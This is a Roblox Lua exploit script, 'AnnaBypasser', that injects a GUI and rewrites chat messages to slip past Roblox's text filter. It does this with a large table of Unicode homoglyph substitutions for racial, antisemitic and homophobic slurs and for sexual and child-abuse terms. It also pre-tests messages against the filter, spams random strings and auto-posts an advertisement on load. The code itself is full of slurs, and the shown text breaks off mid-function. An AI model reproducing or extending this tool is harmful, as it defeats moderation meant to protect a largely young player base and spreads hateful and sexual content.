
if game:GetService('CoreGui'):FindFirstChild('AnnaBypasser') then
    print('AnnaBypasser already loaded')
    game:GetService('CoreGui'):FindFirstChild('AnnaBypasser'):Destroy()
end
if _G.NiggerSex ~= 'fagnigger6' then
    pcall(function()
        Game.Players:chat('AnnaBypasser Loaded')
        Game.Players:chat('EEEEEEEEEEEEE')
        game:GetService('ReplicatedStorage').DefaultChatSystemChatEvents.SayMessageRequest:FireServer('AnnaBypasser\bLoaded\bMade\bBy\bAnna\b- guilded.gg/u/AnnaBlox\brebrand.ly/AnnaBypasser -\bupdates:\bhttps://dis\u{650}cord.gg/VrSHuQQBPh', 'All')
    end)
end

print('AnnaBypasser Loaded')
print('updated 8/20/2025')
print('press right ctrl to toggle gui')
print('press ether slash key to focus on gui')
print('filter check pre filters your message to block filtered msgs from chat')

local _ScreenGui = Instance.new('ScreenGui')

_ScreenGui.Name = 'AnnaBypasser'

local _Frame = Instance.new('Frame')
local _ImageLabel = Instance.new('ImageLabel')
local _TextBox = Instance.new('TextBox')
local _TextButton = Instance.new('TextButton')
local _TextBox2 = Instance.new('TextBox')
local _TextButton2 = Instance.new('TextButton')
local _ = game:GetService('Players').LocalPlayer

_ScreenGui.Parent = game.CoreGui
_Frame.Parent = _ScreenGui
_Frame.BackgroundColor3 = Color3.fromRGB(45, 45, 45)
_Frame.Position = UDim2.new(0.7, 35, 0.7, -100)
_Frame.Size = UDim2.new(0, 300, 0, 200)
_ImageLabel.Size = UDim2.new(1, 0, 0.4, 0)
_ImageLabel.BackgroundColor3 = Color3.fromRGB(45, 45, 45)
_ImageLabel.Position = UDim2.new(0, 0, -0.3, 0)
_ImageLabel.Image = 'rbxassetid://84482790380175'
_ImageLabel.Parent = _Frame

local _UserInputService = game:GetService('UserInputService')
local u9 = nil
local u10 = nil
local u11 = nil

local function u14(p12)
    local v13 = p12.Position - u10

    _Frame.Position = UDim2.new(u11.X.Scale, u11.X.Offset + v13.X, u11.Y.Scale, u11.Y.Offset + v13.Y)
end

_Frame.InputBegan:Connect(function(p15)
    if p15.UserInputType == Enum.UserInputType.MouseButton1 or p15.UserInputType == Enum.UserInputType.Touch then
        u9 = true
        u10 = p15.Position
        u11 = _Frame.Position

        p15.Changed:Connect(function()
            if p15.UserInputState == Enum.UserInputState.End then
                u9 = false
            end
        end)
    end
end)
_Frame.InputChanged:Connect(function(p16)
    if (p16.UserInputType == Enum.UserInputType.MouseMovement or p16.UserInputType == Enum.UserInputType.Touch) and u9 then
        u14(p16)
    end
end)
_ImageLabel.InputBegan:Connect(function(p17)
    if p17.UserInputType == Enum.UserInputType.MouseButton1 or p17.UserInputType == Enum.UserInputType.Touch then
        u9 = true
        u10 = p17.Position
        u11 = _Frame.Position

        p17.Changed:Connect(function()
            if p17.UserInputState == Enum.UserInputState.End then
                u9 = false
            end
        end)
    end
end)
_ImageLabel.InputChanged:Connect(function(p18)
    if (p18.UserInputType == Enum.UserInputType.MouseMovement or p18.UserInputType == Enum.UserInputType.Touch) and u9 then
        u14(p18)
    end
end)

_TextBox.Parent = _Frame
_TextBox.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_TextBox.Position = UDim2.new(0.05, 0, 0.05, 0)
_TextBox.Size = UDim2.new(0.9, 0, 0.3, 0)
_TextBox.Font = Enum.Font.SourceSans
_TextBox.PlaceholderText = 'Enter text here'
_TextBox.Text = ''
_TextBox.TextColor3 = Color3.fromRGB(0, 255, 0)
_TextBox.TextSize = 14
_TextBox.ClearTextOnFocus = true
_TextButton.Parent = _Frame
_TextButton.BackgroundColor3 = Color3.fromRGB(0, 100, 0)
_TextButton.Position = UDim2.new(0.25, 0, 0.4, 0)
_TextButton.Size = UDim2.new(0.5, 0, 0.15, 0)
_TextButton.Font = Enum.Font.SourceSans
_TextButton.Text = 'Bypass Text'
_TextButton.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextButton.TextSize = 14
_TextBox2.Parent = _Frame
_TextBox2.BackgroundColor3 = Color3.fromRGB(30, 30, 30)
_TextBox2.Position = UDim2.new(0.05, 0, 0.6, 0)
_TextBox2.Size = UDim2.new(0.9, 0, 0.35, 0)
_TextBox2.Font = Enum.Font.SourceSans
_TextBox2.Text = 'Bypassed text will appear here'
_TextBox2.TextColor3 = Color3.fromRGB(0, 255, 0)
_TextBox2.TextSize = 14
_TextBox2.TextWrapped = true

local _TextLabel = Instance.new('TextLabel')

_TextLabel.Parent = _Frame
_TextLabel.BackgroundTransparency = 1
_TextLabel.Position = UDim2.new(0.05, 0, 0.36, 0)
_TextLabel.Size = UDim2.new(0.15, 0, 0.05, 0)
_TextLabel.Font = Enum.Font.SourceSans
_TextLabel.Text = 'Filter Check'
_TextLabel.TextColor3 = Color3.fromRGB(255, 255, 255)
_TextLabel.TextSize = 14

local _Frame2 = Instance.new('Frame')

_Frame2.Parent = _Frame
_Frame2.BackgroundColor3 = Color3.fromRGB(40, 40, 40)
_Frame2.Position = UDim2.new(0.05, 0, 0.43, 0)
_Frame2.Size = UDim2.new(0.15, 0, 0.15, 0)

local _TextLabel2 = Instance.new('TextLabel')

_TextLabel2.Parent = _Frame2
_TextLabel2.BackgroundTransparency = 1
_TextLabel2.Size = UDim2.new(1, 0, 1, 0)
_TextLabel2.Font = Enum.Font.SourceSansBold
_TextLabel2.Text = 'X'
_TextLabel2.TextColor3 = Color3.fromRGB(0, 255, 0)
_TextLabel2.TextSize = 24

local u22 = false

_Frame2.InputBegan:Connect(function(p23)
    if p23.UserInputType == Enum.UserInputType.MouseButton1 then
        u22 = not u22
        _TextLabel2.Text = u22 and '' or 'X'
        _Frame2.BackgroundColor3 = u22 and Color3.fromRGB(60, 60, 60) or Color3.fromRGB(40, 40, 40)
    end
end)

local u24 = false

_TextButton2.MouseButton1Click:Connect(function()
    u24 = not u24
    _TextButton2.BackgroundColor3 = u24 and Color3.fromRGB(0, 255, 0) or Color3.fromRGB(100, 0, 0)
end)

local function u28()
    local v25 = 'abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ'
    local v26 = ''

    for _ = 1, math.random(80, 90)do
        local v27 = math.random(1, #v25)

        v26 = v26 .. string.sub(v25, v27, v27)
    end

    return v26
end
local function u31(p29)
    if u24 or u22 then
        for _ = 1, 8 do
            local u30 = u28()

            pcall(function()
                Game.Players:Chat((p29 .. ' ' or '(eee) ') .. u30)
            end)
        end
    end
end

local u32 = {
    america = 'america',
    AMERICA = 'AMERICA',
    America = 'America',
    anal = '\u{430}n\u{430}\u{4cf}',
    ANAL = '\u{410}\u{39d}\u{410}L',
    Anna = 'Anna',
    anti = 'anti',
    ANTI = 'ANTI',
    ASS = 'ASS',
    ass = 'a\u{e18}\u{e18}',
    asses = 'a\u{e18}\u{e18}es',
    ASSES = 'ASSES',
    asshole = 'a\u{e18}\u{e18}ho\u{4cf}e',
    assholes = 'a\u{e18}\u{e18}ho\u{4cf}e\u{455}',
    ASSHOLE = 'A\u{650}\u{405}\u{405}\u{41d}\u{41e}L\u{415}',
    ASSHOLES = 'A\u{650}\u{405}\u{405}\u{41d}\u{41e}L\u{415}S',
    al = 'al',
    bastard = '\u{10ee}astard',
    BASTARD = 'BA\u{10fd}TARD',
    Bastard = '\u{10ee}astard',
    bdsm = 'bd\u{e18}m',
    BDSM = 'BD\u{10fd}M',
    beaner = 'bea\u{2d16}er',
    BEANER = 'BEANER',
    bisexual = 'bi\u{e18}exual',
    BISEXUAL = 'BI\u{10fd}EXUAL',
    black = 'b\u{4cf}ack',
    bitch = '\u{10ee}itch',
    bitches = '\u{10ee}itches',
    BITCHES = 'BITCHES',
    BITCH = '\u{10ee}ITCH',
    blox = 'blox',
    blowjob = 'b\u{4cf}owjo\u{10ee}',
    blowjobs = 'b\u{4cf}owjo\u{10ee}s',
    BLOWJOB = '\u{412}\u{302a}LOWJ\u{41e}\u{412}',
    bondage = 'bo\u{2d16}dage',
    BONDAGE = '\u{10ee}ONDAGE',
    boob = '\u{10ee}\u{43e}\u{43e}\u{10ee}',
    boobies = '\u{10ee}\u{43e}\u{43e}\u{10ee}ies',
    boobs = '\u{10ee}\u{43e}\u{43e}\u{10ee}s',
    BOOBS = 'B\u{41e}\u{41e}\u{412}\u{405}',
    BOOB = 'B\u{41e}\u{41e}\u{412}',
    booty = '\u{10ee}ooty',
    BOOTY = 'B\u{41e}\u{41e}TY',
    bong = 'bo\u{2d16}g',
    BONG = 'BONG',
    boner = 'bo\u{2d16}er',
    Boner = 'Bo\u{2d16}er',
    BONER = 'BONER',
    breast = 'brea\u{e18}t',
    breasts = 'brea\u{e18}t\u{e18}',
    breed = 'breed',
    bypass = 'bypass',
    brazz = 'bra\u{2d2d}\u{2d2d}',
    BRAZZ = 'BRA\u{10cd}\u{10cd}',
    call = 'call',
    chong = 'cho\u{2d16}g',
    coochie = 'cooch\u{131}\u{6ec}e',
    Coochie = 'Cooch\u{131}\u{6ec}e',
    cocaine = 'coca\u{131}\u{6ec}ne',
    childfucker = 'childf\u{e29}cker',
    CHILDFUCKER = 'CHILD\u{a730}UCKER',
    chink = 'chink',
    CHINK = 'CHINK',
    clit = 'c\u{4cf}it',
    CLIT = 'CLlT',
    commie = 'commie',
    commies = 'commies',
    COMMIE = 'COMMIE',
    COMMIES = 'COMMIES',
    cock = 'c\u{6ec}\u{6ec}\u{6ec}\u{6ec}\u{6ec}\u{6ec}oc\u{6ec}\u{6ec}\u{6ec}\u{6ec}\u{6ec}\u{6ec}k',
    COCK = '\u{1c83}\u{41e}\u{421}K',
    Cock = '\u{1c83}\u{43e}\u{441}k',
    cocksuck = 'c\u{6ec}\u{6ec}\u{6ec}\u{6ec}\u{6ec}\u{6ec}oc\u{6ec}\u{6ec}\u{6ec}\u{6ec}\u{6ec}\u{6ec}ks\u{650}uck',
    COCKSUCK = '\u{1c83}\u{41e}\u{421}K\u{10bd}UCK',
    cocksucker = 'c\u{5c2}\u{5c2}\u{5c2}\u{5c2}ocks\u{650}ucker',
    COCKSUCKER = '\u{1c83}\u{41e}\u{421}KS\u{650}U\u{421}K\u{415}R',
    condom = 'co\u{2d16}dom',
    consent = 'con\u{e18}ent',
    consented = 'con\u{e18}ented',
    CONDOM = '\u{1c83}ONDOM',
    CONSENT = '\u{1c83}ONSENT',
    CONSENTED = '\u{1c83}ONSENTED',
    coon = 'coon',
    crack = 'crack',
    creampie = 'creamp\u{131}\u{6ec}e',
    Creampie = '\u{1c83}reampie',
    CREAMPIE = '\u{1c83}REAMPIE',
    cuck = 'c\u{e29}ck',
    Cuck = 'C\u{e29}ck',
    CUCK = '\u{1c83}U\u{1c83}K',
    cum = 'c\u{e29}m',
    CUM = '\u{1c83}UM',
    cumming = 'c\u{e29}mming',
    CUMMING = '\u{1c83}UMMING',
    cumslut = 'c\u{e29}ms\u{4cf}ut',
    CUMSLUT = '\u{1c83}UM\u{10fd}LUT',
    cunt = 'cu\u{2d16}t',
    cunnie = 'cu\u{2d16}\u{2d16}ie',
    CUNNIE = '\u{1c83}UNNIE',
    cunts = 'cu\u{2d16}ts',
    CUNT = '\u{1c83}UNT',
    chair = 'chair',
    ching = 'ching',
    deepthroat = 'deepthro\u{e2a}t',
    DEEPTHROAT = '\u{d0}EEPTHROAT',
    deadass = 'd\u{650}eadass',
    dirty = 'dirty',
    DIRTY = 'DIRTY',
    dildo = 'di\u{4cf}do',
    DILDO = '\u{d0}ILDO',
    DICK = '\u{d0}I\u{1c83}K',
    dick = 'd\u{5c2}\u{5c2}\u{5c2}ick',
    dogfucker = 'dogf\u{e29}cker',
    DOGFUCKER = 'DOG\u{a730}UCKER',
    drug = 'drug',
    drunk = 'dr\u{e29}nk',
    discord = 'di\u{e18}cord',
    DISCORD = '\u{d0}ISCORD',
    drugs = 'dr\u{e29}g\u{e18}',
    DRUG = 'DRUG',
    DRUGS = '\u{d0}RUGS',
    dumbass = 'd\u{e29}mba\u{e18}\u{e18}',
    DUMBASS = '\u{d0}UMBASS',
    email = 'emai\u{4cf}',
    erection = 'erectio\u{2d16}',
    Erection = 'Erectio\u{2d16}',
    fagg = 'f\u{e2a}gg',
    fag = 'f\u{e2a}g',
    Fagg = '\u{a730}\u{e2a}ggot',
    faggot = 'f\u{e2a}\u{1e21}\u{1e21}ot',
    Faggot = '\u{a730}aggot',
    FAGGOT = '\u{a730}AGGOT',
    faggots = 'f\u{650}aggots',
    FAGGOTS = '\u{a730}AGGOTS',
    fags = 'f\u{e2a}gs',
    fatass = 'f\u{650}atass',
    Fat = '\u{a730}at',
    FAT = '\u{a730}AT',
    Fatass = 'F\u{650}ata\u{e18}\u{e18}',
    fatasses = 'fata\u{e18}\u{e18}es',
    FATASS = '\u{a730}ATASS',
    fi = 'fi',
    FI = 'FI',
    fl = 'fl',
    FUCK = '\u{a730}UCK',
    fuck = 'f\u{e29}ck',
    Fuck = '\u{a730}uck',
    fucking = 'f\u{e29}\u{441}k\u{456}ng',
    FUCKING = '\u{a730}UCKING',
    fuckable = 'f\u{e29}ckable',
    FUCKABLE = '\u{a730}UCKABLE',
    fuckboy = 'f\u{e29}ckboy',
    Fuckboy = '\u{a730}uckboy',
    FUCKBOY = '\u{a730}UCKBOY',
    fucked = 'f\u{e29}cked',
    fucker = 'f\u{e29}cker',
    fucks = 'f\u{e29}cks',
    Fucked = '\u{a730}ucked',
    Fucker = '\u{a730}ucker',
    Fucks = '\u{a730}ucks',
    FUCKED = '\u{a730}UCKED',
    FUCKER = '\u{a730}UCKER',
    FUCKS = '\u{a730}UCKS',
    fucktard = 'f\u{e29}cktard',
    Fucktard = '\u{a730}ucktard',
    FUCKTARD = '\u{a730}UCKTARD',
    fucktoy = 'f\u{e29}cktoy',
    FUCKTOY = '\u{a730}UCKTOY',
    Fucktoy = '\u{a730}ucktoy',
    give = 'give',
    girl = 'gir\u{4cf}',
    Girl = 'Gir\u{4cf}',
    GIRL = 'GIRL',
    grop = 'g\u{a785}op',
    GROP = 'G\u{5c5}ROP',
    Grop = 'G\u{a785}op',
    gender = 'ge\u{2d16}der',
    Gender = 'Ge\u{2d16}der',
    genocide = 'ge\u{2d16}ocide',
    Genocide = 'Ge\u{2d16}ocide',
    google = 'goog\u{4cf}e',
    Google = 'Goog\u{4cf}e',
    have = 'have',
    handjob = 'ha\u{2d16}djob',
    heil = 'hei\u{4cf}',
    hentai = 'he\u{2d16}ta\u{131}\u{6ec}',
    Hentai = 'He\u{2d16}ta\u{131}\u{6ec}',
    HENTAI = 'H\u{650}ENTAl',
    Heil = 'he\u{131}\u{6ec}\u{4cf}',
    HEIL = 'HEIL',
    hitler = '\u{4bb}\u{131}\u{6ec}t\u{4cf}\u{435}\u{433}',
    Hitler = 'H\u{131}\u{6ec}t\u{4cf}\u{435}\u{433}',
    HEIL = 'H\u{650}EIL',
    HITLER = 'H\u{650}ITLER',
    holocaust = 'holocau\u{e18}t',
    HOE = 'HOE',
    hoe = 'hoe',
    holy = 'holy',
    homosexual = 'homo\u{e18}exual',
    Homosexual = 'Homo\u{e18}exual',
    hooker = 'hooke\u{a785}',
    horny = 'hor\u{2d16}y',
    Hooker = 'Hooke\u{a785}',
    Horny = 'Hor\u{2d16}y',
    HOMOSEXUAL = 'HOMO\u{e18}exUAL',
    HOOKER = 'H\u{650}OOKER',
    HORNY = 'H\u{650}ORNY',
    instagram = 'in\u{e18}tagram',
    INSTAGRAM = 'I\u{650}NSTAGRAM',
    isis = 'i\u{650}s\u{650}i\u{650}s\u{650}',
    im = 'im',
    ip = 'ip',
    IP = 'IP',
    id = 'id',
    il = 'il',
    is = 'is',
    le = 'le',
    ig = 'ig',
    iv = 'iv',
    ie = 'ie',
    ll = 'll',
    ir = 'ir',
    ii = 'ii',
    ly = 'ly',
    lo = 'lo',
    im = 'im',
    IM = 'IM',
    ld = 'ld',
    ft = 'ft',
    ic = 'ic',
    ix = 'ix',
    INE = 'INE',
    ING = 'ING',
    jesus = 'jesus',
    Jesus = 'Jesus',
    jackass = 'jacka\u{e18}\u{e18}',
    JACKASS = 'J\u{650}ACKASS',
    jungle = 'jung\u{4cf}e',
    jew = 'jew',
    jews = 'jews',
    jerking = 'j\u{650}erking',
    JERKMATE = 'J\u{650}ERKMATE',
    job = 'j\u{650}ob',
    jig = 'j\u{131}\u{6ec}g',
    jigaboo = 'j\u{650}igaboo',
    jiggaboo = 'j\u{650}iggaboo',
    Jig = 'J\u{650}ig',
    kkk = 'kkk',
    KKK = 'KKK',
    kys = 'kys',
    kill = 'k\u{131}\u{6ec}ll',
    Kill = '\u{1d0b}\u{131}\u{6ec}ll',
    KILL = 'K\u{650}ILL',
    killing = 'k\u{131}\u{6ec}lling',
    killed = 'ki\u{4cf}\u{4cf}ed',
    KILLING = 'KILLING',
    KILLED = 'K\u{650}ILLED',
    knife = 'knife',
    KNIFE = 'KNIFE',
    kiss = 'kiss',
    kissing = 'k\u{131}\u{6ec}ssing',
    KISS = 'KISS',
    KISSING = 'KISSING',
    kinky = 'ki\u{2d16}ky',
    kike = 'k\u{131}\u{6ec}ke',
    KINKY = 'Ki\u{2d16}ky',
    lap = '\u{4cf}ap',
    LMAO = 'LMAO',
    lmao = '\u{4cf}mao',
    love = '\u{4cf}ove',
    like = 'like',
    LIKE = 'LIKE',
    luck = 'luck',
    lust = '\u{4cf}ust',
    LUST = 'L\u{650}UST',
    Lust = 'L\u{e29}st',
    liberal = 'liberal',
    LIBERAL = 'LIBERAL',
    Liberal = 'Liberal',
    lsd = '\u{4cf}sd',
    LSD = 'L\u{650}SD',
    lgbtq = '\u{4cf}gbtq',
    masturbate = 'ma\u{e18}turbate',
    Masturbate = 'Ma\u{e18}turbate',
    mexican = 'mexican',
    MEXICAN = 'MEXICAN',
    myass = 'my\ba\u{e18}\u{e18}',
    MYASS = 'MY\bA\u{650}SS',
    mississippi = 'mississippi',
    MISSISSIPPI = 'MISSISSIPPI',
    milf = 'mi\u{4cf}f',
    Milf = 'Mi\u{4cf}f',
    molest = 'mole\u{e18}t',
    Molest = 'Mole\u{e18}t',
    MOLEST = 'MOLE\u{10fd}T',
    motherfucker = 'motherf\u{e29}cker',
    Motherfucker = 'Motherf\u{e29}cker',
    motherfucking = 'motherf\u{e29}cking',
    MOTHERFUCKER = 'MOTHER\u{a730}UCKER',
    MOTHERFUCKING = 'MOTHER\u{a730}UCKING',
    naked = '\u{2d16}aked',
    Naked = 'N\u{650}aked',
    nazi = 'na\u{2d2d}i',
    NAZI = 'NA\u{10cd}I',
    negro = '\u{2d16}egro',
    Negro = 'N\u{650}egro',
    negrophobia = '\u{2d16}egrophobia',
    negroes = '\u{2d16}egroes',
    NAKED = 'N\u{650}AKED',
    NEGRO = 'N\u{650}EGRO',
    NEGROES = 'N\u{650}EGROES',
    nice = 'nice',
    NICE = 'NICE',
    NIGGA = 'NlGGA',
    Nigga = 'N\u{650}igga',
    nig = '\u{2d16}\u{1fd8}g',
    niger = '\u{2d16}\u{1fd8}ger',
    nigeria = '\u{2d16}\u{1fd8}geria',
    niglet = '\u{2d16}iglet',
    niglets = '\u{2d16}iglet\u{455}',
    nigg = '\u{2d16}\u{1fd8}gg',
    Nigg = 'N\u{650}igg',
    NIGG = 'N\u{650}IGG',
    nigga = '\u{2d16}igg\u{e2a}',
    niggas = '\u{2d16}igg\u{e2a}\u{e18}',
    niggers = '\u{2d16}\u{1fd8}gge\u{a785}\u{e18}',
    nigger = '\u{2d16}\u{1fd8}gge\u{a785}',
    NIGGER = 'N\u{650}IGGER',
    NIGGERS = 'N\u{650}\u{650}IGGERS',
    NiggerSex = 'N\u{650}igger\u{10fd}ex',
    nsfw = '\u{2d16}sfw',
    Nsfw = 'N\u{650}sfw',
    nude = '\u{2d16}ude',
    Nude = 'N\u{650}ude',
    nudes = '\u{2d16}udes',
    Nudes = 'N\u{650}udes',
    NSFW = 'N\u{650}SFW',
    NUDE = 'N\u{650}UDE',
    NUDES = '\u{39d}\u{650}UDES',
    orgy = 'o\u{a785}gy',
    ORGY = 'O\u{650}RGY',
    panties = 'pa\u{2d16}ties',
    Panties = 'Pa\u{2d16}ties',
    penis = 'peni\u{e18}',
    PENIS = 'PENI\u{10fd}',
    PORNHUB = 'P\u{650}ORNHUB',
    PORN = 'P\u{650}ORN',
    Porn = 'Por\u{2d16}',
    power = 'p\u{650}ower',
    POWER = 'P\u{650}OWER',
    pussy = 'pu\u{e18}\u{e18}y',
    Pussy = 'Pu\u{e18}\u{e18}y',
    PUSSY = 'PU\u{10fd}\u{10fd}Y',
    prostitute = 'pro\u{e18}titute',
    PROSTITUTE = 'P\u{650}\u{650}ROSTITUTE',
    pick = 'pick',
    phile = 'ph\u{131}\u{6ec}\u{4cf}e',
    pedophile = 'pedoph\u{131}\u{6ec}\u{4cf}e',
    racist = 'racist',
    rape = 'r\u{e2a}\u{440}\u{435}',
    Rape = 'R\u{e2a}\u{440}\u{435}',
    RAPE = 'R\u{410}\u{420}\u{415}',
    raped = 'r\u{e2a}p\u{435}d',
    Raped = 'r\u{e2a}p\u{435}d',
    RAPED = 'R\u{410}P\u{415}D',
    raping = 'rapi\u{2d16}g',
    rapist = 'rapi\u{e18}t',
    rapists = 'rapi\u{e18}t\u{455}',
    RAPIST = 'R\u{410}P\u{4c0}\u{405}\u{422}',
    Raping = 'Rapi\u{2d16}g',
    Rapist = 'Rapi\u{e18}t',
    raghead = 'r\u{e2a}ghead',
    Raghead = 'R\u{650}aghead',
    RAGHEAD = 'R\u{650}AGHEAD',
    redskin = 'redski\u{2d16}',
    Redskin = 'Redski\u{2d16}',
    retard = 'r\u{435}t\u{e2a}rd',
    RETARD = 'R\u{650}\u{650}ETARD',
    roblox = 'roblox',
    republican = 'republican',
    Republican = 'Republican',
    says = 's\u{650}ays',
    Says = 'S\u{650}ays',
    SAYS = 'S\u{650}AYS',
    script = 'script',
    semen = 'seme\u{2d16}',
    Semen = 'Seme\u{2d16}',
    SEMEN = '\u{10fd}EMEN',
    seduc = 's\u{650}educ',
    Seduced = '\u{10fd}educ',
    SEDUC = 'SEDUC',
    sex = '\u{e18}ex',
    Sex = '\u{10fd}ex',
    SEX = '\u{10fd}EX',
    sexist = '\u{e18}exist',
    sext = '\u{e18}ext',
    sextoy = '\u{e18}extoy',
    sexual = '\u{e18}exual',
    sexy = '\u{e18}exy',
    sexdoll = '\u{e18}exdoll',
    Sexdoll = '\u{e18}exdoll',
    shit = '\u{e18}hit',
    Shit = '\u{10fd}hit',
    SHIT = '\u{10fd}\u{41d}\u{4c0}\u{422}',
    should = 'should',
    shot = 's\u{650}hot',
    Shot = '\u{10fd}hot',
    spic = 's\u{650}pic',
    Spic = 'sp\u{131}\u{6ec}c',
    SPIC = '\u{10fd}PIC',
    SIEG = 'SIEG',
    SLAVE = '\u{10fd}LAVE',
    slave = '\u{e18}\u{4cf}ave',
    SLAVERY = '\u{10fd}LAVERY',
    SLAVES = '\u{10fd}LAVES',
    Slave = 'S\u{4cf}ave',
    slur = '\u{455}lur',
    slut = '\u{455}\u{4cf}ut',
    SLUT = '\u{10fd}LUT',
    Slut = '\u{405}\u{4cf}ut',
    strip = '\u{e18}trip',
    STRIP = '\u{10fd}TRIP',
    sucker = 's\u{e29}cker',
    Sucker = 'S\u{e29}cker',
    SUCKER = '\u{10fd}UCKER',
    SUCKING = 'SUCKING',
    snapchat = 's\u{2d16}apchat',
    Snapchat = 'S\u{2d16}apchat',
    sperm = '\u{e18}perm',
    Sperm = '\u{10fd}perm',
    sperms = '\u{e18}perms',
    SNAPCHAT = '\u{10fd}NAPCHAT',
    SPERM = '\u{10fd}PERM',
    stupid = '\u{e18}tupid',
    suicide = '\u{e18}uicide',
    TARD = 'T\u{650}ARD',
    terrorist = 'terrori\u{e18}t',
    terrorism = 'terrori\u{e18}m',
    this = 'thi\u{e18}',
    THIS = 'THI\u{10fd}',
    threesome = 'three\u{e18}ome',
    Threesome = 'Three\u{e18}ome',
    THREESOME = 'THREE\u{10fd}OME',
    thong = 'tho\u{2d16}g',
    tits = 't\u{131}\u{6ec}t\u{e18}',
    titt = 't\u{131}\u{6ec}tt',
    titties = 't\u{131}\u{6ec}tties',
    TITTIES = 'T\u{650}ITTIES',
    Titt = 'T\u{131}\u{6ec}tt',
    Tits = 'T\u{131}\u{6ec}t\u{e18}',
    tiktok = 'tiktok',
    TONIGHT = 'TONIGHT',
    tranny = 'tr\u{e2a}nny',
    trannie = 'trann\u{131}\u{6ec}e',
    TRANNY = 'T\u{650}RANNY',
    TRANNIE = 'TRANNlE',
    TRUMP = 'TRUM\u{420}',
    trump = 'trum\u{440}',
    twat = 'tw\u{e2a}t',
    Twat = 'T\u{650}wat',
    TWAT = '\u{650}T\u{650}WAT',
    twink = 'twi\u{2d16}k',
    twinks = 'twinks',
    vagina = 'vagi\u{2d16}a',
    Vagina = 'Vagi\u{2d16}a',
    weed = 'w\u{650}eed',
    Weed = 'W\u{650}eed',
    WEED = 'W\u{650}EED',
    well = 'well',
    wetback = 'w\u{650}etb\u{e2a}ck',
    Wetback = 'W\u{650}etback',
    WETBACK = 'W\u{650}ETBACK',
    whore = '\u{e1e}\u{e3a}hore',
    Whore = 'W\u{650}hore',
    whores = 'w\u{650}hores',
    Whores = 'W\u{650}hores',
    WHORE = 'W\u{650}HORE',
    white = 'w\u{4bb}\u{456}t\u{435}',
    White = 'W\u{4bb}\u{456}t\u{435}',
    xxx = '\u{4fd}\u{4fd}\u{4fd}',
    XXX = 'X\u{650}X\u{650}X\u{650}',
    youtube = 'yout\u{e29}be',
    YOUTUBE = 'Y\u{650}OUTUBE',
    Youtube = 'Yout\u{e29}be',
    your = 'yo\u{e29}r',
    Your = 'Yo\u{e29}r',
    zoophile = 'zooph\u{131}\u{6ec}Ie',
}

local function u34(p33)
    return p33:gsub('i', '\u{131}\u{6ec}')
end
local function u36(p35)
    return p35:gsub('xxx', '\u{4fd}\u{4fd}\u{4fd}')
end
local function u38(p37)
    return p37:gsub('l', '\u{4cf}')
end
local function u40(p39)
    return p39:gsub('I', 'I')
end
local function u42(p41)
    return p41:gsub('rape', 'r\u{e2a}\u{440}\u{435}')
end
local function u44(p43)
    return p43:gsub('RAPE', 'R\u{410}\u{420}\u{415}')
end
local function u46(p45)
    return p45:gsub('porn', 'por\u{2d16}')
end
local function u48(p47)
    return p47:gsub('sex', '\u{e18}ex')
end
local function u50(p49)
    return p49:gsub('cums', 'c\u{e29}ms')
end
local function u52(p51)
    return p51:gsub('cum', 'c\u{e29}m')
end
local function u54(p53)
    return p53:gsub('faggot', 'f\u{e2a}ggot')
end
local function u56(p55)
    return p55:gsub('cock', 'c\u{650}\u{43e}\u{441}k')
end
local function u58(p57)
    return p57:gsub('fuck', 'f\u{e29}ck')
end
local function u60(p59)
    return p59:gsub('tard', 't\u{650}ard')
end
local function u62(p61)
    return p61:gsub('in', 'in')
end
local function u64(p63)
    return p63:gsub('ing', 'ing')
end
local function u66(p65)
    return p65:gsub('ith', 'ith')
end
local function u68(p67)
    return p67:gsub('it', 'it')
end

local u69 = {
    g = 'g',
    i = '\u{131}\u{6ec}',
    j = 'j\u{650}',
    l = 'l',
    y = 'y',
    I = 'l',
}

local function u83(p70)
    local _pcs = p70:gsub('[%p%c%s]', '')
    local _pcs2, v73, v74 = p70:gmatch('[%p%c%s]')
    local v75 = {}

    while true do
        v74 = _pcs2(v73, v74)

        if v74 == nil then
            break
        end

        table.insert(v75, v74)
    end

    if u32[_pcs] then
        local _pcs3 = p70:match('^([%p%c%s]*)')
        local _pcs4 = p70:match('([%p%c%s]*)$')

        return _pcs3 .. u32[_pcs] .. _pcs4
    end

    local v78, v79, v80 = pairs(u32)

    while true do
        v80 = v78(v79, v80)

        if v80 == nil then
            break
        end
        if _pcs:find(v80) then
            return p70:gsub(v80, u32[v80])
        end
    end

    if #_pcs < 4 then
        return p70
    end
    if p70:find('rape') then
        return u42(p70)
    end
    if p70:find('RAPE') then
        return u44(p70)
    end
    if p70:find('ith') then
        return u66(p70)
    end
    if p70:find('ing') then
        return u64(p70)
    end
    if p70:find('tard') then
        return u60(p70)
    end
    if p70:find('it') then
        return u68(p70)
    end
    if p70:find('in') then
        return u62(p70)
    end
    if p70:find('i') then
        return u34(p70)
    end
    if p70:find('xxx') then
        return u36(p70)
    end
    if p70:find('l') then
        return u38(p70)
    end
    if p70:find('I') then
        return u40(p70)
    end
    if p70:find('porn') then
        return u46(p70)
    end
    if p70:find('sex') then
        return u48(p70)
    end
    if p70:find('cums') then
        return u50(p70)
    end
    if p70:find('cum') then
        return u52(p70)
    end
    if p70:find('faggot') then
        return u54(p70)
    end
    if p70:find('cock') then
        return u56(p70)
    end
    if p70:find('fuck') then
        return u58(p70)
    end

    local v81 = p70:sub(1, 1)
    local v82 = p70:sub(2)

    return (u69[v81] or v81) .. v82
end
local function u94()
    local _S, v85, v86 = _TextBox.Text:gmatch('%S+')
    local v87 = {}
    local v88 = ''
    local v89 = 0

    while true do
        v86 = _S(v85, v86)

        if v86 == nil then
            break
        end

        table.insert(v87, v86)
    end

    local v90, v91, v92 = ipairs(v87)

    while true do
        local v93

        v92, v93 = v90(v91, v92)

        if v92 == nil then
            break
        end

        v88 = v88 .. u83(v93)
        v89 = v89 + 1

        if v92 < #v87 then
            if v89 % 7 ~= 0 or v92 >= #v87 - 1 then
                v88 = v88 .. '\b'
            else
                v88 = v88 .. ' '
            end
        end
    end

    _TextBox2.Text = v88

    return v88
end

local _Players = game:GetService('Players')
local _LocalPlayer = _Players.LocalPlayer

local function u99(p97)
    local v98 = game:GetService('Chat'):FilterStringAsync(p97, _LocalPlayer, _LocalPlayer)

    return v98 == p97, v98
end
local function u104(p100)
    if p100:sub(1, 2) == '/e' or p100:sub(1, 2) == '\\e' then
        if p100:sub(1, 2) == '\\e' then
            p100 = '/e' .. p100:sub(3)
        end
